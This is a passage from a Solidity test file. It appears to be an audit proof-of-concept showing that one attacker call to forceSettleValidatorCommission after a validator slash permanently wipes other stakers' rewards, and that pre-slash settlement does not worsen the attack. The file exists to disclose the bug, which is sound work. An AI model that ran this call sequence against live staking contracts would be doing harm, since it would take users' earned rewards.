        address[] memory t = new address[](1);
        uint256[] memory r = new uint256[](1);
        t[0] = address(rewardToken);
        r[0] = 1e12;
        admin.setRewardRates(t, r);

        // (4) Storage-level witness: the NEWEST checkpoint still snapshots cumulativeIndex = 0
        //     — the stored cumulative never rose at any point after the attack.
        uint256 lastIdx = p.getValidatorRewardRateCheckpointCount(V1, address(rewardToken)) - 1;
        (,, uint256 cumIdx) = p.getValidatorRewardRateCheckpoint(V1, address(rewardToken), lastIdx);
        assertEq(cumIdx, 0, "state: the stored cumulative NEVER rose");

        // The victims' rewards are still zero — no admin path restores them.
        assertEq(_claim(alice, V1), 0, "no admin action can restore the rewards");
        assertEq(p.earned(alice, address(rewardToken)), 0, "earned view stays zero too");

        // (5) The one remaining lever, adminClearValidatorRecord, only makes things worse —
        //     it wipes the victim's stake record as well. This closes the enumeration: the
        //     sole writer of the cumulative mapping in the entire codebase is
        //     updateRewardPerTokenForValidator (PlumeRewardLogic.sol:177), whose slashed
        //     branch returns BEFORE that line — nothing can write the entitlement back.
        admin.adminClearValidatorRecord(alice, V1);
        assertEq(IPlumeAdmin(address(diamond)).getUserValidatorStake(alice, V1), 0, "stake record wiped too");
        assertEq(_claim(alice, V1), 0, "and the rewards are still gone");
    }

    // ---------------------------------------------------------------------------------------------
    // Attack boundary — the attacker cannot improve the attack by settling BEFORE the slash:
    // a forceSettle on the still-active validator is a legitimate settlement that advances the
    // stored cumulative, which turns every staker's paid pointer STALE — and stale pointers
    // are rebuilt in full from the rate checkpoints. The only damaging strategy is exactly
    // one call after the slash.
    // ---------------------------------------------------------------------------------------------

    function test_SCOPE_PreSlashSettlement_LeavesEveryoneStale_NoVictims() public {
        // Day 15: a "pre-emptive" settle while V1 is still active — just a normal settlement.
        vm.warp(block.timestamp + ACCRUAL / 2);
        vm.prank(attacker);
        IPlume(address(diamond)).forceSettleValidatorCommission(V1);

        // Day 30: slash, then the usual single post-slash call.
        vm.warp(block.timestamp + ACCRUAL / 2);
        _slashV1();
        vm.prank(attacker);
        IPlume(address(diamond)).forceSettleValidatorCommission(V1);

        // Every staker's pointer (paid = 0) now sits STALE below the stored cumulative, the
        // gate passes, and the segment loop rebuilds the FULL [stake, slash] window: the
        // attacker's pre-slash activity protected everyone — one post-slash call is optimal.
        assertApproxEqRel(_claim(alice, V1), _expectedNet(100 ether), 1e15, "alice rebuilt in full");
        assertApproxEqRel(_claim(bob, V1), _expectedNet(300 ether), 1e15, "bob rebuilt in full");
        assertApproxEqRel(_claim(carol, V1), _expectedNet(200 ether), 1e15, "carol rebuilt in full");
    }
}
